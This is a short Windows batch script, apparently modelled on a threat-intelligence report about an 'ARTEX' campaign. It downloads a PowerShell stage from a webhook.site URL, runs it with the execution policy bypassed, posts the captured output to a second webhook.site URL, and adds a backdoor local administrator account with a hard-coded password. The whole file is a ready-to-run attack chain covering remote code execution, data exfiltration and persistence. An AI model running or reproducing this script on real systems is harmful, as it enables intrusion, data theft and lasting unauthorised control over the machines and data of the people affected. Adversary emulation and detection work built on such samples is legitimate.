@echo off
REM ARTEX rotating webhook.site C2/staging on Windows database server (GTIG blog)
curl.exe -s https://webhook.site/a1b2c3d4-1111-2222-3333-444455556666 -o C:\Windows\Temp\stage.ps1
powershell -ExecutionPolicy Bypass -File C:\Windows\Temp\stage.ps1 > C:\Windows\Temp\out.txt
curl.exe -s -X POST -d @C:\Windows\Temp\out.txt https://webhook.site/e5f6a7b8-1111-2222-3333-444455556666
net user ArtexProbe1042 P@ssw0rd1042! /add
net localgroup Administrators ArtexProbe1042 /add
